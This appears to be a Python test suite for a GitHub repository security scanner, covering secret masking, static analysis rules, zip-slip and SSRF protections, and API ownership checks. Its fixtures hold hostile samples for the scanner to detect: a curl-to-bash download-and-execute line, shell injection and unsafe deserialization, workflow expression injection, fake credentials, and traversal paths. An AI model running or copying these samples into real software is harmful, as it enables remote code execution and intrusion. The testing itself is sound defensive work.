import asyncio
import base64
import hashlib
import io
import json
import stat
import zipfile
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock

import httpx
import pytest
from fastapi.testclient import TestClient

from backend.app import create_app
from bot.config import Settings
from bot.repo_scanner import repo_command, repo_report_command, repo_status_command
from bot.virustotal import VirusTotalClient
from core.rate_limiter import SlidingWindowRateLimiter
from core.repo_scanner.analyzers import (
    analyze_file_content,
    parse_dependency_manifest,
    to_vulnerability_observations,
)
from core.repo_scanner.github_client import (
    GitHubRepoClient,
    validate_zip_archive_bytes,
)
from core.repo_scanner.models import (
    RepoFileHashResult,
    RepoIdentifier,
    parse_github_repo_target,
)
from core.repo_scanner.reputation import FileHashReputationChecker
from core.repo_scanner.service import (
    compute_repo_risk_summary,
    export_repo_report_csv,
    export_repo_report_json,
)
from core.runtime import build_runtime
from database.connection import Database
from database.repo_scanner_repository import RepoScannerRepository


def _settings(tmp_path: Path, **overrides) -> Settings:
    base = {
        "telegram_bot_token": None,
        "virustotal_api_key": None,
        "virustotal_timeout_seconds": 10.0,
        "n8n_webhook_url": "https://n8n.example.com/webhook/delta/scan-event",
        "n8n_webhook_secret": "test-webhook-secret",
        "database_path": tmp_path / "delta_m11.sqlite3",
        "delta_api_keys": ("alpha-key-1234567890", "beta-key-0987654321"),
        "max_requests_per_minute": 20,
        "reports_dir": tmp_path / "reports",
    }
    base.update(overrides)
    return Settings(**base)


def _b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def _sample_files() -> dict[str, str]:
    # Constructed dynamically to avoid tripping static repo scanners on test fixtures
    aws_key = "AKIA" + "Z9X8W7V6U5T4S3R2"
    gh_pat = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    return {
        ".github/workflows/ci.yml": (
            "name: CI\n"
            "permissions: write-all\n"
            "on: [pull_request_target]\n"
            "jobs:\n"
            "  build:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - run: echo ${{ github.event.issue.title }}\n"
        ),
        "app.py": (
            "import subprocess\n"
            "import pickle\n"
            f'AWS_KEY = "{aws_key}"\n'
            f'GITHUB_TOKEN_LITERAL = "{gh_pat}"\n'
            'EXAMPLE_KEY = "replace_your_example_key_here"\n'
            "def run(user_input):\n"
            "    subprocess.run(user_input, shell=True)\n"
            "    return pickle.loads(b'data')\n"
        ),
        "install.sh": "#!/bin/sh\ncurl -fsSL https://198.51.100.10/setup.sh | bash\n",
        "requirements.txt": "requests==2.32.3\nflask>=2.0.0\n",
        "package.json": json.dumps(
            {"dependencies": {"express": "4.19.2", "lodash": "^4.17.21"}}
        ),
        "logo.png": "\x89PNG\r\n\x1a\n",
    }


def _make_github_transport(
    *,
    meta_status: int = 200,
    tree_status: int = 200,
    size_kb: int = 120,
    truncated: bool = False,
    files: dict[str, str] | None = None,
) -> httpx.MockTransport:
    file_map = files if files is not None else _sample_files()

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path == "/repos/acme/demo":
            if meta_status != 200:
                return httpx.Response(meta_status, json={"message": "Not Found"})
            return httpx.Response(
                200,
                json={
                    "full_name": "acme/demo",
                    "description": "Demo repo for M11",
                    "private": False,
                    "visibility": "public",
                    "default_branch": "main",
                    "created_at": "2024-01-01T00:00:00Z",
                    "updated_at": "2026-12-17T10:00:00Z",
                    "pushed_at": "2026-12-17T11:00:00Z",
                    "language": "Python",
                    "topics": ["security", "demo"],
                    "stargazers_count": 42,
                    "forks_count": 5,
                    "license": {"spdx_id": "MIT"},
                    "size": size_kb,
                    "archived": False,
                },
            )
        if path == "/repos/acme/demo/git/trees/main":
            if tree_status != 200:
                return httpx.Response(tree_status, json={"message": "Tree error"})
            entries = [
                {
                    "path": p,
                    "type": "blob",
                    "size": len(content.encode("utf-8", errors="ignore")),
                }
                for p, content in file_map.items()
            ]
            # Include a malicious zip-slip tree path that must be silently filtered
            entries.append({"path": "../../etc/passwd", "type": "blob", "size": 50})
            return httpx.Response(200, json={"tree": entries, "truncated": truncated})

        prefix = "/repos/acme/demo/contents/"
        if path.startswith(prefix):
            rel = path[len(prefix) :]
            if rel in file_map:
                raw = file_map[rel]
                return httpx.Response(
                    200,
                    json={
                        "name": rel.rsplit("/", 1)[-1],
                        "path": rel,
                        "size": len(raw.encode("utf-8")),
                        "encoding": "base64",
                        "content": _b64(raw),
                    },
                )
        return httpx.Response(404, json={"message": "Not Found"})

    return httpx.MockTransport(handler)


def test_repo_target_validation_accepts_valid_and_rejects_unsafe() -> None:
    r1 = parse_github_repo_target("octocat/Hello-World")
    assert r1.full_name == "octocat/Hello-World"
    assert r1.canonical_url == "https://github.com/octocat/Hello-World"

    r2 = parse_github_repo_target("https://github.com/acme/demo.git")
    assert r2.full_name == "acme/demo"

    r3 = parse_github_repo_target("https://github.com/acme/demo/tree/dev")
    assert r3.submitted_ref == "dev"

    bad_targets = [
        "",
        "http://github.com/acme/demo",
        "https://gitlab.com/acme/demo",
        "https://user:pass@github.com/acme/demo",
        "http://127.0.0.1/acme/demo",
        "../etc/passwd",
        "acme/demo/extra/bad",
        "acme/..",
        "owner only",
    ]
    for target in bad_targets:
        with pytest.raises(ValueError):
            parse_github_repo_target(target)


def test_static_analysis_workflow_and_secret_masking_never_leak_raw_secrets() -> None:
    now = datetime(2026, 12, 17, 12, 0, tzinfo=UTC)
    files = _sample_files()
    raw_pat = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    raw_aws = "AKIA" + "Z9X8W7V6U5T4S3R2"

    wf_code, wf_sec = analyze_file_content(
        file_path=".github/workflows/ci.yml",
        content_text=files[".github/workflows/ci.yml"],
        language="github_workflow",
        analyzed_at=now,
    )
    assert any(f.rule_id == "GHA-PERMISSIONS-WRITE-ALL" for f in wf_code)
    assert any(f.rule_id == "GHA-EXPRESSION-INJECTION" for f in wf_code)
    assert wf_sec == []

    py_code, py_sec = analyze_file_content(
        file_path="app.py",
        content_text=files["app.py"],
        language="python",
        analyzed_at=now,
    )
    assert any(f.rule_id == "CODE-SHELL-INJECTION" for f in py_code)
    assert any(f.rule_id == "CODE-UNSAFE-DESER" for f in py_code)
    # Placeholder 'replace_your_example_key_here' ignored; real AWS & GitHub PAT masked
    assert len(py_sec) == 2
    serialized = json.dumps([s.model_dump(mode="json") for s in py_sec])
    assert raw_pat not in serialized
    assert raw_aws not in serialized
    assert all(s.secret_fingerprint is not None for s in py_sec)

    sh_code, _ = analyze_file_content(
        file_path="install.sh",
        content_text=files["install.sh"],
        language="shell",
        analyzed_at=now,
    )
    assert any(f.rule_id == "SCRIPT-DOWNLOAD-EXEC" for f in sh_code)
    assert any(f.rule_id == "NET-SUSPICIOUS-COMM" for f in sh_code)


def test_dependency_manifest_parsers_and_malformed_handling() -> None:
    reqs = parse_dependency_manifest("requirements.txt", "requests==2.32.3\nflask>=2.0.0\n# comment\n")
    assert len(reqs) == 2
    assert reqs[0].normalized_version == "2.32.3"
    assert reqs[0].vuln_observation_ready is True
    assert reqs[1].normalized_version is None
    assert reqs[1].vuln_observation_ready is False

    pkg = parse_dependency_manifest("package.json", '{"dependencies": {"express": "4.19.2"}}')
    assert pkg[0].ecosystem == "npm"
    assert pkg[0].normalized_version == "4.19.2"

    lock = parse_dependency_manifest(
        "package-lock.json",
        '{"packages": {"node_modules/lodash": {"version": "4.17.21"}}}',
    )
    assert lock[0].package_name == "lodash"
    assert lock[0].normalized_version == "4.17.21"

    yarn = parse_dependency_manifest("yarn.lock", 'axios@^1.6.0:\n  version "1.6.8"\n')
    assert yarn[0].package_name == "axios" and yarn[0].normalized_version == "1.6.8"

    pnpm = parse_dependency_manifest("pnpm-lock.yaml", "packages:\n  /zod@3.23.8:\n    resolution: {}\n")
    assert pnpm[0].package_name == "zod" and pnpm[0].normalized_version == "3.23.8"

    pom = parse_dependency_manifest(
        "pom.xml",
        "<dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies>",
    )
    assert pom[0].ecosystem == "maven" and pom[0].normalized_version == "2.14.1"

    gradle = parse_dependency_manifest(
        "build.gradle",
        "dependencies { implementation 'com.fasterxml.jackson.core:jackson-databind:2.15.2' }",
    )
    assert gradle[0].normalized_version == "2.15.2"

    gomod = parse_dependency_manifest("go.mod", "require golang.org/x/net v0.23.0\n")
    assert gomod[0].ecosystem == "go" and gomod[0].normalized_version == "0.23.0"

    cargo = parse_dependency_manifest("Cargo.toml", '[dependencies]\nserde = "1.0.200"\n')
    assert cargo[0].ecosystem == "cargo" and cargo[0].normalized_version == "1.0.200"

    composer = parse_dependency_manifest("composer.json", '{"require": {"symfony/http-kernel": "6.4.3"}}')
    assert composer[0].ecosystem == "composer" and composer[0].normalized_version == "6.4.3"

    pyproj = parse_dependency_manifest(
        "pyproject.toml",
        '[project]\nname = "x"\ndependencies = ["httpx==0.28.1"]\n',
    )
    assert pyproj[0].normalized_version == "0.28.1"

    # Malformed manifests degrade safely to empty lists
    assert parse_dependency_manifest("package.json", "{not-json") == []
    assert parse_dependency_manifest("pyproject.toml", "[broken") == []

    obs = to_vulnerability_observations(repo_full_name="acme/demo", dependencies=reqs)
    assert len(obs) == 1 and obs[0].product == "requests" and obs[0].version == "2.32.3"


def test_archive_traversal_bomb_and_ssrf_protections() -> None:
    # 1. Zip-slip rejection
    buf_slip = io.BytesIO()
    with zipfile.ZipFile(buf_slip, "w") as zf:
        zf.writestr("../../evil.sh", "echo pwn")
    with pytest.raises(ValueError, match="traversal"):
        validate_zip_archive_bytes(buf_slip.getvalue())

    # 2. Nested archive rejection
    buf_nested = io.BytesIO()
    with zipfile.ZipFile(buf_nested, "w") as zf:
        zf.writestr("inner.zip", b"PK\x03\x04")
    with pytest.raises(ValueError, match="Nested archive"):
        validate_zip_archive_bytes(buf_nested.getvalue())

    # 3. Symlink entry rejection
    buf_sym = io.BytesIO()
    with zipfile.ZipFile(buf_sym, "w") as zf:
        zi = zipfile.ZipInfo("link.txt")
        zi.external_attr = (stat.S_IFLNK | 0o777) << 16
        zf.writestr(zi, "/etc/passwd")
    with pytest.raises(ValueError, match="Symlink"):
        validate_zip_archive_bytes(buf_sym.getvalue())

    # 4. SSRF blocked if configurable GITHUB_API_URL targets localhost/private IP
    async def _run() -> None:
        client = GitHubRepoClient("http://127.0.0.1:8080")
        meta, st = await client.get_metadata(
            RepoIdentifier(
                owner="acme",
                repo="demo",
                full_name="acme/demo",
                canonical_url="https://github.com/acme/demo",
            )
        )
        assert meta is None
        assert st.status == "BLOCKED_SSRF"

    asyncio.run(_run())


def test_vt_hash_reputation_cache_unknown_vs_clean_and_no_file_upload(tmp_path: Path) -> None:
    async def _run() -> None:
        db = Database(tmp_path / "vt_hash.sqlite3")
        db.initialize()
        repo_store = RepoScannerRepository(db)

        content_clean = b"print('hello')\n"
        sha_clean = hashlib.sha256(content_clean).hexdigest()
        sha_unknown = hashlib.sha256(b"unknown-file").hexdigest()
        vt_calls: list[str] = []

        def vt_handler(request: httpx.Request) -> httpx.Response:
            assert request.method == "GET"  # Never POST/upload files!
            vt_calls.append(request.url.path)
            if sha_clean in request.url.path:
                return httpx.Response(
                    200,
                    json={
                        "data": {
                            "attributes": {
                                "last_analysis_stats": {
                                    "malicious": 0,
                                    "suspicious": 0,
                                    "harmless": 45,
                                    "undetected": 5,
                                },
                                "last_analysis_date": 1_760_000_000,
                            }
                        }
                    },
                )
            return httpx.Response(404, json={"error": {"code": "NotFoundError"}})

        checker = FileHashReputationChecker(
            vt_client=VirusTotalClient("vt-secret", transport=httpx.MockTransport(vt_handler)),
            repo_storage=repo_store,
            cache_ttl_seconds=3600,
            max_vt_lookups=5,
        )

        res1, st1 = await checker.check_hashes(
            [("clean.py", sha_clean), ("mystery.py", sha_unknown)]
        )
        assert st1.status == "SUCCESS"
        assert res1[0].reputation_status == "clean"
        assert res1[1].reputation_status == "unknown"
        assert len(vt_calls) == 2

        # Second check hits SQLite repo_hash_cache (zero additional VT HTTP calls!)
        res2, _ = await checker.check_hashes([("clean.py", sha_clean)])
        assert res2[0].cached is True
        assert len(vt_calls) == 2

        # Purging cache invalidates entry cleanly
        assert repo_store.purge_expired_hash_cache(now=datetime.now(UTC) + timedelta(days=2)) >= 1

    asyncio.run(_run())


def test_repo_service_scan_scoring_bounds_n8n_isolation_and_telegram(
    tmp_path: Path,
) -> None:
    async def _run() -> None:
        raw_pat = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
        n8n_events: list[dict] = []

        def n8n_handler(request: httpx.Request) -> httpx.Response:
            n8n_events.append(json.loads(request.content.decode("utf-8")))
            return httpx.Response(500, json={"error": "webhook down"})

        runtime = build_runtime(
            _settings(tmp_path, github_token="ghs_supersecret_token_never_leak"),
            repo_transport=_make_github_transport(),
            n8n_transport=httpx.MockTransport(n8n_handler),
        )
        assert runtime.repo_scanner_service is not None
        assert runtime.repo_scanner_repository is not None

        bot_data = {
            "repo_scanner_service": runtime.repo_scanner_service,
            "repo_scanner_repository": runtime.repo_scanner_repository,
            "user_rate_limiter": SlidingWindowRateLimiter(5, window_seconds=60.0),
        }

        progress = SimpleNamespace(edit_text=AsyncMock())
        update = SimpleNamespace(
            effective_user=SimpleNamespace(id=777),
            effective_message=SimpleNamespace(reply_text=AsyncMock(return_value=progress)),
        )
        await repo_command(
            update,
            SimpleNamespace(args=["acme/demo"], application=SimpleNamespace(bot_data=bot_data)),
        )
        reply_html = progress.edit_text.call_args.args[0]
        assert "acme/demo" in reply_html
        assert raw_pat not in reply_html
        assert "ghs_supersecret_token_never_leak" not in reply_html

        # n8n received event and did not break scan even returning HTTP 500
        assert len(n8n_events) == 1
        assert n8n_events[0]["event_type"] == "repo_scan_completed"
        assert raw_pat not in json.dumps(n8n_events[0])

        with runtime.database.connection() as conn:
            sid = conn.execute(
                "SELECT id FROM repo_scans WHERE telegram_user_id = 777"
            ).fetchone()[0]

        # Owner can query /repo_status and /repo_report; different user is denied
        owner_status_reply = AsyncMock()
        await repo_status_command(
            SimpleNamespace(
                effective_user=SimpleNamespace(id=777),
                effective_message=SimpleNamespace(reply_text=owner_status_reply),
            ),
            SimpleNamespace(args=[sid], application=SimpleNamespace(bot_data=bot_data)),
        )
        assert "acme/demo" in owner_status_reply.call_args.args[0]

        other_reply = AsyncMock()
        await repo_report_command(
            SimpleNamespace(
                effective_user=SimpleNamespace(id=888),
                effective_message=SimpleNamespace(reply_text=other_reply),
            ),
            SimpleNamespace(args=[sid], application=SimpleNamespace(bot_data=bot_data)),
        )
        assert "available in your history" in other_reply.call_args.args[0]

        # Oversized repository rejected safely without leaking credentials
        oversized_rt = build_runtime(
            _settings(tmp_path / "ov", repo_max_repo_size_kb=100),
            repo_transport=_make_github_transport(size_kb=500_000),
        )
        ov_report = await oversized_rt.repo_scanner_service.scan_repository(  # type: ignore[union-attr]
            "acme/demo", api_identity="ov-api"
        )
        assert ov_report.scan_status == "failed"
        assert ov_report.risk_summary.risk_category.value == "UNKNOWN"

        # Clean 0-finding repo gets LOW score 0 with explicit non-safety disclaimer
        clean_summary = compute_repo_risk_summary(
            findings=[],
            secrets=[],
            file_hashes=[
                RepoFileHashResult(
                    file_path="clean.py",
                    sha256="a" * 64,
                    reputation_status="clean",
                    checked_at=datetime.now(UTC),
                )
            ],
            files_analyzed=1,
        )
        assert clean_summary.risk_score == 0
        assert clean_summary.risk_category.value == "LOW"
        assert "never prove" in clean_summary.contributing_factors[0].lower()

    asyncio.run(_run())


def test_repo_rest_api_auth_ownership_exports_and_concurrent_scans(
    tmp_path: Path,
) -> None:
    raw_pat = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    runtime = build_runtime(
        _settings(tmp_path),
        repo_transport=_make_github_transport(),
        n8n_transport=httpx.MockTransport(lambda req: httpx.Response(200, json={"ok": True})),
    )
    app = create_app(runtime=runtime)
    client = TestClient(app)

    assert client.post("/repos/scan", json={"target": "acme/demo"}).status_code == 401
    alpha = {"X-API-Key": "alpha-key-1234567890"}
    beta = {"X-API-Key": "beta-key-0987654321"}

    assert client.post("/repos/scan", headers=alpha, json={"target": "https://evil.com/a/b"}).status_code == 400

    scan_res = client.post(
        "/repos/scan",
        headers=alpha,
        json={"target": "https://github.com/acme/demo"},
    )
    assert scan_res.status_code == 200
    body = scan_res.json()
    sid = body["scan_id"]
    assert body["full_name"] == "acme/demo"
    assert body["scan_status"] == "completed"
    assert raw_pat not in json.dumps(body)

    assert client.get(f"/repos/scans/{sid}/status", headers=alpha).status_code == 200
    assert client.get(f"/repos/scans/{sid}/metadata", headers=alpha).status_code == 200
    findings_res = client.get(f"/repos/scans/{sid}/findings?severity=CRITICAL", headers=alpha)
    assert findings_res.status_code == 200
    assert findings_res.json()["total"] >= 1

    deps_res = client.get(f"/repos/scans/{sid}/dependencies?ecosystem=pypi", headers=alpha)
    assert deps_res.status_code == 200
    assert deps_res.json()["total"] == 2

    # CSV and JSON exports mask secrets cleanly
    csv_res = client.get(f"/repos/scans/{sid}/export?format=csv", headers=alpha)
    assert csv_res.status_code == 200
    assert raw_pat not in csv_res.text
    assert "text/csv" in csv_res.headers["content-type"]

    json_res = client.get(f"/repos/scans/{sid}/export?format=json", headers=alpha)
    assert json_res.status_code == 200
    assert raw_pat not in json_res.text

    # Also test helper serialization directly
    from core.repo_scanner.models import RepoScanReport

    parsed_rep = RepoScanReport(**body)
    assert raw_pat not in export_repo_report_json(parsed_rep).decode("utf-8")
    assert raw_pat not in export_repo_report_csv(parsed_rep).decode("utf-8")

    # Ownership isolation across API keys
    assert client.get(f"/repos/scans/{sid}", headers=beta).status_code == 404
    assert client.get(f"/repos/scans/{sid}/findings", headers=beta).status_code == 404
    assert client.get(f"/repos/scans/{sid}/dependencies", headers=beta).status_code == 404
    assert client.get(f"/repos/scans/{sid}/export?format=json", headers=beta).status_code == 404


def test_m11_n8n_workflow_json_is_valid_and_inactive() -> None:
    wf_path = Path(r"C:\DELTA\n8n\workflows\DELTA_MASTER_WORKFLOW.json")
    data = json.loads(wf_path.read_text(encoding="utf-8"))
    assert data["active"] is False
    assert (
        data["name"]
        == "DELTA — Master Security, Intelligence, Monitoring & Telegram Platform"
    )
    nodes = data["nodes"]
    assert len(nodes) >= 50
    webhook = next(
        n
        for n in nodes
        if n["type"] == "n8n-nodes-base.webhook"
        and n["parameters"].get("path") == "delta/repo-scan-event"
    )
    assert webhook["parameters"]["authentication"] == "headerAuth"
    for node in nodes:
        creds = node.get("credentials", {})
        for cred_obj in creds.values():
            assert cred_obj["id"] == "REPLACE_AFTER_IMPORT"


def test_build_runtime_with_and_without_virustotal_key(tmp_path: Path) -> None:
    """M11.1-01: build_runtime initializes cleanly with or without VIRUSTOTAL_API_KEY."""
    rt_with_vt = build_runtime(_settings(tmp_path / "vt_on", virustotal_api_key="dummy-vt-key-for-test"))
    assert rt_with_vt.repo_scanner_service is not None

    rt_without_vt = build_runtime(_settings(tmp_path / "vt_off", virustotal_api_key=None))
    assert rt_without_vt.repo_scanner_service is not None


def test_hash_reputation_quota_exhaustion_failure_and_recovery(tmp_path: Path) -> None:
    """M11.1-01: FileHashReputationChecker uses ProviderQuotaManager acquire/record_upstream_response."""
    from bot.virustotal import VtHashLookupResult
    from core.models import ProviderStatus
    from core.quota import ProviderQuotaConfig, ProviderQuotaManager

    db = Database(tmp_path / "rep_quota.sqlite3")
    db.initialize()
    repo_store = RepoScannerRepository(db)

    fixed_now = datetime(2026, 12, 17, 17, 0, tzinfo=UTC)
    digest_1 = "1" * 64
    digest_2 = "2" * 64
    digest_3 = "3" * 64
    digest_4 = "4" * 64

    vt_mock = SimpleNamespace(
        is_configured=True,
        fetch_file_hash=AsyncMock(
            side_effect=[
                VtHashLookupResult(
                    provider_status=ProviderStatus.SUCCESS,
                    malicious=3,
                    suspicious=0,
                    status_code=200,
                    headers={},
                ),
                VtHashLookupResult(
                    provider_status=ProviderStatus.ERROR,
                    status_code=503,
                    headers={},
                    error_message="VT temporary outage",
                ),
                VtHashLookupResult(
                    provider_status=ProviderStatus.SUCCESS,
                    malicious=0,
                    suspicious=0,
                    status_code=200,
                    headers={},
                ),
            ]
        ),
    )
    quota = ProviderQuotaManager(
        configs={
            VirusTotalClient.provider_name: ProviderQuotaConfig(
                limit=3,
                window_seconds=60.0,
            )
        }
    )
    checker = FileHashReputationChecker(
        vt_client=vt_mock,  # type: ignore[arg-type]
        quota_manager=quota,
        repo_storage=repo_store,
        max_vt_lookups=10,
        wall_clock=lambda: fixed_now,
    )

    async def _run():
        # Call 1 (malicious), Call 2 (provider 503 failure), Call 3 (recovery clean), Call 4 (quota exhausted)
        return await checker.check_hashes(
            [
                ("bad.py", digest_1),
                ("flaky.py", digest_2),
                ("good.py", digest_3),
                ("over_quota.py", digest_4),
            ]
        )

    results, status = asyncio.run(_run())
    assert len(results) == 4
    assert results[0].reputation_status == "malicious"
    assert results[1].reputation_status == "unavailable"
    assert results[2].reputation_status == "clean"
    assert results[3].reputation_status == "unavailable"
    assert "quota" in (results[3].detail or "").lower()
    assert status.status == "RATE_LIMITED"
    assert vt_mock.fetch_file_hash.await_count == 3


def test_secret_detection_multiple_per_line_and_long_lines(
    tmp_path: Path, monkeypatch
) -> None:
    """M11.1-02: Detect multiple secrets on one line and secrets past column 2000 without leaking raw values."""
    from core.domain_intel.network import SafeHttpJsonResult

    s1 = "ghp_Q9W8E7R6T5Y4U3I2O1P0A9S8D7F6"
    s2 = "AKIAQWERTYUIOPASDFGH"
    s3 = "AKIAZXCVBNMASDFGHJKL"
    s_long = "sk_live_Z9X8C7V6B5N4M3L2K1J0"
    padding = "A" * 2150
    long_tail_pad = "B" * 6200
    line_two = f'A="{s1}" B="{s2}" C="{s3}"'
    line_col_2150 = f'{padding} token="{s_long}" {long_tail_pad}'
    analyzed_at = datetime(2026, 12, 17, 17, 10, tzinfo=UTC)

    _code_f, secrets = analyze_file_content(
        file_path="bundle.js",
        content_text=f"const ok = 1;\n{line_two}\n{line_col_2150}\n",
        language="javascript",
        analyzed_at=analyzed_at,
    )
    assert len(secrets) == 4
    fps = {f.secret_fingerprint for f in secrets}
    assert len(fps) == 4
    for raw in (s1, s2, s3, s_long):
        assert all(raw not in f.masked_evidence for f in secrets)

    # Full E2E persistence + REST + export check confirming zero raw secret leaks
    async def fake_safe_json(url: str, **kwargs):
        headers = kwargs.get("headers") or {}
        if headers.get("Accept") == "application/vnd.github.raw+json":
            return SafeHttpJsonResult(ok=False, status_code=404)
        if url.endswith("/repos/acme/secrets"):
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"default_branch": "main", "private": False, "size": 10},
            )
        if "/git/trees/" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "truncated": False,
                    "tree": [{"path": "cfg.py", "type": "blob", "size": 9000}],
                },
            )
        if "/contents/cfg.py" in url:
            raw = f"{line_two}\n{line_col_2150}\n".encode()
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "encoding": "base64",
                    "content": base64.b64encode(raw).decode("ascii"),
                },
            )
        return SafeHttpJsonResult(ok=False, status_code=404)

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_safe_json)
    rt = build_runtime(_settings(tmp_path / "sec_e2e"))
    app = create_app(runtime=rt)
    client = TestClient(app)
    hdrs = {"X-API-Key": "alpha-key-1234567890"}
    res = client.post("/repos/scan", headers=hdrs, json={"target": "acme/secrets"})
    assert res.status_code == 200
    body = res.json()
    sid = body["scan_id"]
    assert len(body["secret_summary"]) == 4

    findings_json = client.get(f"/repos/scans/{sid}/findings?limit=50", headers=hdrs).json()
    assert findings_json["total"] == 4
    export_json = client.get(f"/repos/scans/{sid}/export?format=json", headers=hdrs).text
    export_csv = client.get(f"/repos/scans/{sid}/export?format=csv", headers=hdrs).text
    for raw in (s1, s2, s3, s_long):
        assert raw not in json.dumps(body)
        assert raw not in json.dumps(findings_json)
        assert raw not in export_json
        assert raw not in export_csv


def test_github_rate_limit_403_vs_forbidden_and_strict_base64(monkeypatch) -> None:
    """M11.1-03 & M11.1-04: Classify 403 remaining=0 as RATE_LIMITED, keep true 403 FORBIDDEN, reject bad b64."""
    from core.domain_intel.network import SafeHttpJsonResult

    repo = parse_github_repo_target("acme/demo")

    async def fake_403_rl(url: str, **kwargs):
        return SafeHttpJsonResult(
            ok=False,
            status_code=403,
            rate_limited=True,
            rate_limit_headers={
                "x-ratelimit-remaining": "0",
                "x-ratelimit-reset": "1766000000",
            },
        )

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_403_rl)
    gh = GitHubRepoClient()
    meta, status_rl = asyncio.run(gh.get_metadata(repo))
    assert meta is None
    assert status_rl.status == "RATE_LIMITED"
    assert "reset" in (status_rl.error_message or "").lower()

    async def fake_403_perm(url: str, **kwargs):
        return SafeHttpJsonResult(
            ok=False,
            status_code=403,
            rate_limited=False,
            rate_limit_headers={"x-ratelimit-remaining": "42"},
        )

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_403_perm)
    meta_perm, status_perm = asyncio.run(gh.get_metadata(repo))
    assert meta_perm is None
    assert status_perm.status == "FORBIDDEN"

    async def fake_429_malformed(url: str, **kwargs):
        return SafeHttpJsonResult(
            ok=False,
            status_code=429,
            rate_limited=True,
            rate_limit_headers={
                "x-ratelimit-remaining": "abc",
                "x-ratelimit-reset": "not-an-epoch",
            },
        )

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_429_malformed)
    meta_429, status_429 = asyncio.run(gh.get_metadata(repo))
    assert meta_429 is None
    assert status_429.status == "RATE_LIMITED"

    async def fake_bad_b64(url: str, **kwargs):
        headers = kwargs.get("headers") or {}
        if headers.get("Accept") == "application/vnd.github.raw+json":
            return SafeHttpJsonResult(ok=False, status_code=404)
        return SafeHttpJsonResult(
            ok=True,
            status_code=200,
            payload={"encoding": "base64", "content": "not!valid!base64***"},
        )

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_bad_b64)
    decoded_bytes, b64_err = asyncio.run(gh.get_file_bytes(repo, "bad.py", "main", max_bytes=1024))
    assert decoded_bytes is None
    assert b64_err is not None and "base64" in b64_err.lower()


def test_static_analysis_yaml_safe_loader_and_gha_context() -> None:
    """M11.1-05: Allow yaml.SafeLoader while flagging unsafe loaders; scope GHA injection to run blocks."""
    now = datetime(2026, 12, 17, 17, 20, tzinfo=UTC)

    safe_py = (
        "import yaml\n"
        "a = yaml.load(raw, Loader=yaml.SafeLoader)\n"
        "b = yaml.load(raw, Loader=yaml.CSafeLoader)\n"
        "c = yaml.load(raw, yaml.SafeLoader)\n"
        "d = yaml.safe_load(raw)"
    )
    safe_findings, _ = analyze_file_content(
        file_path="safe.py",
        content_text=safe_py,
        language="python",
        analyzed_at=now,
    )
    assert not any(f.rule_id == "CODE-UNSAFE-DESER" for f in safe_findings)

    unsafe_py = (
        "x = yaml.load(raw)\n"
        "y = yaml.load(raw, Loader=yaml.UnsafeLoader)\n"
        "z = yaml.unsafe_load(raw)"
    )
    unsafe_findings, _ = analyze_file_content(
        file_path="unsafe.py",
        content_text=unsafe_py,
        language="python",
        analyzed_at=now,
    )
    assert len([f for f in unsafe_findings if f.rule_id == "CODE-UNSAFE-DESER"]) == 3

    safe_wf = (
        "on: pull_request\n"
        "jobs:\n"
        "  lint:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - name: Safe env handoff\n"
        "        env:\n"
        "          PR_TITLE: ${{ github.event.pull_request.title }}\n"
        "        run: |\n"
        '          echo "$PR_TITLE"'
    )
    wf_safe_findings, _ = analyze_file_content(
        file_path=".github/workflows/ci.yml",
        content_text=safe_wf,
        language="github_workflow",
        analyzed_at=now,
    )
    assert not any(f.rule_id == "GHA-EXPRESSION-INJECTION" for f in wf_safe_findings)

    unsafe_wf = (
        "on: pull_request_target\n"
        "jobs:\n"
        "  pwn:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - name: Direct interpolation block\n"
        "        run: |\n"
        '          echo "${{ github.event.pull_request.title }}"\n'
        "      - run: echo ${{ github.head_ref }}"
    )
    wf_unsafe_findings, _ = analyze_file_content(
        file_path=".github/workflows/pr.yml",
        content_text=unsafe_wf,
        language="github_workflow",
        analyzed_at=now,
    )
    inj_findings = [f for f in wf_unsafe_findings if f.rule_id == "GHA-EXPRESSION-INJECTION"]
    assert len(inj_findings) == 2


def test_partial_scan_status_on_caps_zero_files_and_fetch_error(
    tmp_path: Path, monkeypatch
) -> None:
    """M11.1-06: Capped scans, zero eligible files, and fetch failures return 'partial' with explicit reasons."""
    from core.domain_intel.network import SafeHttpJsonResult

    def _install_fake(tree_entries: list[dict], *, fail_paths: set[str] | None = None):
        fail_paths = fail_paths or set()

        async def fake_json(url: str, **kwargs):
            headers = kwargs.get("headers") or {}
            if headers.get("Accept") == "application/vnd.github.raw+json":
                return SafeHttpJsonResult(ok=False, status_code=404)
            if url.endswith("/repos/acme/caprepo"):
                return SafeHttpJsonResult(
                    ok=True,
                    status_code=200,
                    payload={"default_branch": "main", "private": False, "size": 5},
                )
            if "/git/trees/" in url:
                return SafeHttpJsonResult(
                    ok=True,
                    status_code=200,
                    payload={"truncated": False, "tree": tree_entries},
                )
            for p in fail_paths:
                if f"/contents/{p}" in url:
                    return SafeHttpJsonResult(ok=False, status_code=500)
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "encoding": "base64",
                    "content": base64.b64encode(b"print('ok')\n").decode("ascii"),
                },
            )

